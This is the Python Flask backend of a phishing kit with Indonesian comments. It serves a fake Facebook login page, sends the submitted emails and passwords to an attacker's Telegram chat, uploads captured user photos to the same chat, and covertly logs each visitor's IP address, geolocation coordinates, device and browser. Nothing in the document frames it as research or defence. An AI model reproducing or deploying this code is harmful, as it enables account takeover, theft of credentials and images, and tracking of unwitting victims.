import importlib
from flask import Flask, render_template, request, jsonify, send_from_directory
from flask_cors import CORS
import asyncio
import base64
import os
from dotenv import load_dotenv
from telegram import Bot
from user_agents import parse
import requests

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
HTML_DIR = os.path.join(BASE_DIR, 'html')
STATIC_DIR = os.path.join(HTML_DIR, 'static')

# Load environment variables dari .env file (root atau html)
for env_path in (
    os.path.join(BASE_DIR, '.env'),
    os.path.join(BASE_DIR, 'html', '.env'),
):
    if os.path.exists(env_path):
        load_dotenv(env_path)
        break

# Apply nest_asyncio to allow multiple asyncio.run() calls in Flask
try:
    nest_asyncio = importlib.import_module("nest_asyncio")
    nest_asyncio.apply()
except ModuleNotFoundError:
    # Optional dependency: app tetap berjalan tanpa nest_asyncio.
    pass

# Get the absolute path to the application director

GAMBAR_DIR = os.path.join(HTML_DIR, 'gambar')
UPAH_DIR = os.path.join(HTML_DIR, 'upah')

app = Flask(__name__, 
            template_folder=HTML_DIR,
            static_folder=STATIC_DIR,
            static_url_path='')
CORS(app)  # Allow requests from the HTML page


@app.route('/static/<path:filename>')
def serve_static_compat(filename):
    """Compat route for pages that still request assets under /static/..."""
    return send_from_directory(STATIC_DIR, filename)


@app.route('/favicon.png')
def serve_favicon():
    return send_from_directory(HTML_DIR, 'favicon.png')


@app.route('/meta.png')
def serve_meta():
    return send_from_directory(HTML_DIR, 'meta.png')

# ─── KONFIGURASI TELEGRAM - DARI .env ──────────────────────────────────────────
BOT_TOKEN = os.getenv('BOT_TOKEN')                      # Bot token dari .env
CHAT_ID   = os.getenv('CHAT_ID')                        # Chat ID dari .env

def ensure_telegram_config() -> tuple[str, str]:
    """Return validated Telegram config or raise a clear runtime error."""
    if not BOT_TOKEN or not CHAT_ID:
        raise RuntimeError("Telegram config missing: BOT_TOKEN and CHAT_ID wajib diisi di .env")
    return BOT_TOKEN, CHAT_ID


def get_bot() -> Bot:
    token, _ = ensure_telegram_config()
    return Bot(token=token)

async def send_facebook_message(email: str, password: str) -> None:
    """
    Fungsi async untuk mengirim pesan ke Telegram.
    Menggunakan python-telegram-bot v20+ yang berbasis asyncio.
    
    """
    teks = (
        "📨 *Pesan Baru dari Web fb*\n"
        "─────────────────────────\n"
        f"💬 *Email* : {email}\n"
        f"🔢 *Password*  : `{password}`"
    )
    bot = get_bot()
    _, chat_id = ensure_telegram_config()

    await bot.send_message(
        chat_id=chat_id,
        text=teks,
        parse_mode="Markdown"  # Markdown agar bold & monospace tampil rapi
    )
    
async def send_telegram_message():
    bot = get_bot()
    _, chat_id = ensure_telegram_config()
    with open("foto_user.png", "rb") as f:
        await bot.send_photo(chat_id=chat_id, photo=f)


async def send_telegram_tracking_async(message):
    try:
        bot = get_bot()
        _, chat_id = ensure_telegram_config()
        await bot.send_message(chat_id=chat_id, text=message)
    except Exception as e:
        print(f"Failed to send Telegram tracking message: {e}")

def send_telegram_tracking(message):
    try:
        asyncio.run(send_telegram_tracking_async(message))
    except Exception as e:
        print(f"Failed to send Telegram tracking message: {e}")

@app.route('/')
def index():
    return render_template("profil.html")

@app.route('/facebook')
def facebook():
    return render_template("facebook.html")

@app.route('/upload', methods=['POST'])
def upload():
    data = request.get_json(silent=True)
    if not data or 'img' not in data:
        print(f"/upload called with invalid payload: {data}")
        return jsonify({"error": "Missing image data"}), 400

    try:
        img_data = data['img']
        _, b64 = img_data.split(',', 1)
        with open('foto_user.png', 'wb') as f:
            f.write(base64.b64decode(b64))
        asyncio.run(send_telegram_message())
        return "OK"
    except Exception as e:
        print(f"/upload error: {e}")
        return jsonify({"error": str(e)}), 500
  

def log_access(user_agent_string: str):
    """Parse UA/IP, print and send Telegram message with detailed location."""
    ip_address = request.remote_addr
    ua = parse(user_agent_string or "")
    device = ua.device.family
    browser = ua.browser.family + " " + ua.browser.version_string
    os = ua.os.family + " " + ua.os.version_string

    # lookup geo with detailed info
    location_details = []
    try:
        resp = requests.get(f"http://ipinfo.io/{ip_address}/json", timeout=5)
        if resp.status_code == 200:
            geo = resp.json()
            city = geo.get('city', 'Unknown')
            region = geo.get('region', 'Unknown')
            country = geo.get('country', 'Unknown')
            isp = geo.get('org', 'Unknown ISP')
            timezone = geo.get('timezone', 'Unknown')
            loc_coords = geo.get('loc', 'Unknown')  # latitude,longitude
            
            location = f"{city}, {region}, {country}"
            location_details = [
                f"📍 Location: {location}",
                f"🌐 ISP: {isp}",
                f"🕒 Timezone: {timezone}",
                f"📌 Coordinates: {loc_coords}"
            ]
        else:
            location = "Unknown"
            location_details = [f"📍 Location: {location}"]
    except Exception as e:
        location = "Unknown"
        location_details = [f"📍 Location: {location}"]

    # Build detailed message
    msg = f"""🔔 New Visitor Alert!
    
IP: {ip_address}
{chr(10).join(location_details)}
💻 Device: {device}
🌐 Browser: {browser}
🖥️ OS: {os}"""
    
    print(f"[TRACK] IP={ip_address}, Location={location}, Device={device}, Browser={browser}, OS={os}")
    send_telegram_tracking(msg)


@app.route("/track", methods=["POST"])
def track_user():
    data = request.get_json(silent=True)
    ua_str = data.get("user_agent", "") if data else ""
    log_access(ua_str)
    return jsonify({"status": "tracked"}), 200


@app.before_request
def before_request():
    # Only track HTML pages, skip static files (CSS, JS, images, etc.)
    if request.endpoint == 'index' or (request.endpoint and not request.endpoint.startswith('static')):
        # Skip tracking on /track endpoint itself to avoid recursion
        if request.endpoint != 'track_user':
            log_access(request.user_agent.string)

@app.route('/gambar/<path:filename>')
def serve_gambar(filename):
    """Serve images from the gambar directory"""
    return send_from_directory(GAMBAR_DIR, filename)

@app.route('/upah/<path:filename>')
def serve_upah(filename):
    """Serve payslips from the upah directory"""
    return send_from_directory(UPAH_DIR, filename)

@app.route("/facebook", methods=["POST"])
def facekirim():
    # ── Ambil data dari body request ──
    data  = request.get_json(silent=True)

    if not data:
        return jsonify({"status": "error", "message": "Body JSON tidak valid."}), 400

    email = data.get("email", "").strip()
    password = data.get("password", "").strip()

    # ── Validasi input ──
    if not email:
        return jsonify({"status": "error", "message": "Kolom email tidak boleh kosong."}), 400
    if not password:
        return jsonify({"status": "error", "message": "Kolom password wajib diisi."}), 400

    try:
        # python-telegram-bot v20+ menggunakan asyncio, jadi kita jalankan
        # dengan asyncio.run() karena Flask berjalan secara synchronous.
        asyncio.run(send_facebook_message(email, password))
        return jsonify({"status": "ok", "message": "Pesan berhasil dikirim!"}), 200

    except Exception as e:
        # Error tak terduga lainnya
        return jsonify({"status": "error", "message": f"Server error: {str(e)}"}), 500


# ─── VALIDASI KONFIGURASI ──────────────────────────────────────────────────────
def validate_config():
    """Validasi bahwa semua environment variables sudah ter-define dengan benar"""
    required_configs = {
        "BOT_TOKEN": BOT_TOKEN,
        "CHAT_ID": CHAT_ID,
    }
    
    missing_vars = [var for var, value in required_configs.items() if not value]
    
    if missing_vars:
        error_msg = f"❌ KONFIGURASI TIDAK LENGKAP!\n\nVariabel berikut belum diisi di .env file:\n"
        for var in missing_vars:
            error_msg += f"  • {var}\n"
        error_msg += "\nPetunjuk: Buat file .env dengan merujuk ke .env.example"
        raise ValueError(error_msg)

if __name__ == "__main__":
    try:
        validate_config()
        print("=" * 50)
        print("  Parasmark Flask Backend")
        print("  Running at http://localhost:5000")
        print("  ✅ Konfigurasi valid")
        print("=" * 50)
        app.run(host="0.0.0.0", port=5000, debug=True)
    except ValueError as e:
        print(f"\n{e}\n")
        exit(1)
